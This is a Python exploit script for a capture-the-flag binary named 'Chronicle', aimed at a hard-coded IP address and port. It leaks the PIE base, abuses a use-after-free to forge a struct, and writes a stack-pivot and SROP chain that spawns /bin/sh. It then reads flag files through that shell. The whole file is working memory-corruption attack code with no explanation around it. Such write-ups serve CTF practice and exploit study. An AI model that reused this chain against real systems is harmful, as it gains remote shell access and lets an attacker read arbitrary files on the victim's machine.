#!/usr/bin/env python3
# BackdoorCTF 2026 - Chronicle
# UAF on the journal chunk -> fake dossier -> write into board_state ->
# stack pivot (mov rsp, rdx; ret) -> SROP -> execve("/bin/sh")
from pwn import SigreturnFrame, context, p64
import re, socket, struct, sys, time

HOST = '136.71.32.116'
PORT = 6025
PROMPT = b'chronicle# '

class Client:
    def __init__(self, host=HOST, port=PORT):
        self.s = socket.create_connection((host, port), timeout=10)
        self.buf = b''
        self.recv_until(PROMPT, 30)

    def recv_until(self, needle, timeout=20.0):
        self.s.settimeout(timeout)
        while needle not in self.buf:
            c = self.s.recv(65536)
            if not c:
                break
            self.buf += c
        i = self.buf.find(needle)
        if i < 0:
            out, self.buf = self.buf, b''
            return out
        out = self.buf[:i]
        self.buf = self.buf[i + len(needle):]
        return out

    def cmd(self, line, timeout=20.0):
        if isinstance(line, str):
            line = line.encode()
        self.s.sendall(line + b'\n')
        return self.recv_until(PROMPT, timeout)

    def cmd_text(self, line, timeout=20.0):
        return ANSI.sub(b'', self.cmd(line, timeout)).decode('utf-8', 'replace')

    def close(self):
        self.s.close()

context.arch = 'amd64'
ANSI = re.compile(rb'\x1b\[[0-9;]*m')

# binary offsets
RENDER_ENTRY = 0x1210
VECTOR_SHIFT = 0x30d0   # mov rsp, rdx ; ret
POP_RAX      = 0x30b0   # pop rax ; ret
SYSCALL      = 0x30c0   # syscall ; ret
BOARD_STATE  = 0xb000
SHOW_FN      = 0x40     # board_state + 0x40 = 0xb040
SHOW_ARG     = 0x48     # board_state + 0x48 = 0xb048
CHAIN_OFF    = 0x100    # board_state + 0x100 = 0xb100
BINSH_OFF    = 0x400
ARGV_OFF     = 0x500
STACK_OFF    = 0x800

def edit(c, i, pos, data):
    c.s.sendall(f'edit {i} {pos} {len(data)}\n'.encode() + data)
    out = ANSI.sub(b'', c.recv_until(b'chronicle# ', 20))
    return out.decode()

def read(c, i, pos, n):
    out = c.cmd(f'read {i} {pos} {n}')
    assert out.endswith(b'\n'), repr(out)
    return out[:-1]

def parse_id(text):
    m = re.search(r'0x[0-9a-fA-F]+', text)
    return int(m.group(0), 16)

def main():
    c = Client()

    # 1) PIE leak: allocate the 0x100-byte display, free it, reclaim with a 256-byte draft
    print(c.cmd_text('display add').strip())
    print(c.cmd_text('display close').strip())
    print(c.cmd_text('draft add 256').strip())
    leak = read(c, 0, 0, 256)
    render_entry = struct.unpack_from('<Q', leak, 0x18)[0]
    pie = render_entry - RENDER_ENTRY
    print(f'[+] render_entry = {render_entry:#x}  pie = {pie:#x}')
    assert pie & 0xfff == 0, 'bad PIE leak'

    # 2) Create the journal, then free it through the draft close path.
    #    draft_shelve() clears active but leaves the global dossier pointer dangling.
    out = c.cmd_text('journal add')
    print(out.strip())
    jid = parse_id(out)
    print(c.cmd_text(f'draft close {jid}').strip())

    # 3) Reclaim the freed 0x80 chunk with a normal draft and forge a dossier struct.
    out = c.cmd_text('draft add 128')
    print(out.strip())
    did = parse_id(out)

    fake = bytearray(0x80)
    fake[0:4] = b'JRNL'
    struct.pack_into('<Q', fake, 0x10, pie + BOARD_STATE)  # buf
    struct.pack_into('<Q', fake, 0x18, 0x800)              # len
    struct.pack_into('<Q', fake, 0x20, 0x800)              # cap
    fake[0x28:0x2d] = b'label'
    struct.pack_into('<Q', fake, 0x48, 0x33)
    fake[0x50:0x5d] = b'local journal'
    print('edit:', repr(edit(c, did, 0, bytes(fake))))

    # 4) Build the SROP chain inside board_state.
    chain_addr = pie + BOARD_STATE + CHAIN_OFF
    frame = SigreturnFrame()
    frame.rax = 59                       # execve
    frame.rdi = pie + BOARD_STATE + BINSH_OFF
    frame.rsi = pie + BOARD_STATE + ARGV_OFF
    frame.rdx = 0
    frame.rsp = pie + BOARD_STATE + STACK_OFF
    frame.rip = pie + SYSCALL
    fr = bytes(frame)

    payload = bytearray(0x800)
    struct.pack_into('<Q', payload, SHOW_FN, pie + VECTOR_SHIFT)  # show() calls this
    struct.pack_into('<Q', payload, SHOW_ARG, chain_addr)         # rdx = new rsp
    base = CHAIN_OFF
    struct.pack_into('<Q', payload, base + 0x00, pie + POP_RAX)
    struct.pack_into('<Q', payload, base + 0x08, 15)              # rt_sigreturn
    struct.pack_into('<Q', payload, base + 0x10, pie + SYSCALL)
    payload[base + 0x18: base + 0x18 + len(fr)] = fr
    payload[BINSH_OFF:BINSH_OFF + 8] = b'/bin/sh\0'
    struct.pack_into('<Q', payload, ARGV_OFF, pie + BOARD_STATE + BINSH_OFF)
    struct.pack_into('<Q', payload, ARGV_OFF + 8, 0)

    # 5) apply 0x800: entry_apply -> read_block(dossier->buf, 0x800)
    c.s.sendall(b'apply 2048\n' + bytes(payload))
    out = ANSI.sub(b'', c.recv_until(b'chronicle# ', 20))
    print('apply:', repr(out))
    if b'applied' not in out:
        print('[-] apply failed')
        sys.exit(1)

    # 6) show -> display_show -> board_state[0x1040](0, 0, arg) -> pivot -> SROP -> shell
    c.s.sendall(b'show\n')
    time.sleep(0.5)
    c.s.sendall(b'id; cat flag.txt; cat /flag* 2>/dev/null; echo PWNED\n')
    c.s.settimeout(10)
    data = b''
    try:
        while b'PWNED' not in data:
            chunk = c.s.recv(65536)
            if not chunk:
                break
            data += chunk
    except Exception as e:
        print('recv err', e)
    print('--- shell ---')
    print(ANSI.sub(b'', data).decode('utf-8', 'replace'))

if __name__ == '__main__':
    main()
